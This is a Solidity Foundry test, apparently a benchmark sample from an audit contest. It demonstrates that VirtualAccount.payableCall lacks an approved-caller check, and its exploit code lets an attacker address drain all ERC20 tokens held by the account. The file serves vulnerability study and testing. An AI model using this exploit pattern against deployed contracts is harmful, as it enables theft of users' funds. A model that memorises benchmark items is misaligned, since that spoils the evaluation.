// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2023-09-maia__H1
// Bug: VirtualAccount.payableCall is public with no requiresApprovedCaller gate (unlike call /
//      withdraw*), so anyone can execute arbitrary calls that drain the account.
// Test: fund the VirtualAccount with an ERC20; an unauthorized attacker calls payableCall to
//      transfer those tokens to themselves.
pragma solidity 0.8.19;

import {Vm} from "forge-std/Vm.sol";
import {StdAssertions} from "forge-std/StdAssertions.sol";
import {VirtualAccount, PayableCall} from "../../contracts/code4rena/2023-09-maia/H1_VirtualAccount/VirtualAccount.sol";

contract MockERC20 {
    mapping(address => uint256) public balanceOf;
    function mint(address to, uint256 amount) external { balanceOf[to] += amount; }
    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract VirtualAccountPocTest is StdAssertions {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    VirtualAccount account;
    MockERC20 token;
    address user = address(0xA11CE);
    address port = address(0xB0B); // never consulted by payableCall
    address attacker = address(0xBAD);

    function setUp() public {
        token = new MockERC20();
        account = new VirtualAccount(user, port);
        token.mint(address(account), 1000e18);
    }

    function test_payableCall_anyoneCanDrainERC20() public {
        assertEq(token.balanceOf(address(account)), 1000e18);
        PayableCall[] memory calls = new PayableCall[](1);
        calls[0] = PayableCall({
            target: address(token),
            callData: abi.encodeWithSignature("transfer(address,uint256)", attacker, 1000e18),
            value: 0
        });
        vm.prank(attacker);
        account.payableCall(calls);
        assertEq(token.balanceOf(attacker), 1000e18, "attacker drained ERC20 via payableCall");
        assertEq(token.balanceOf(address(account)), 0);
    }
}
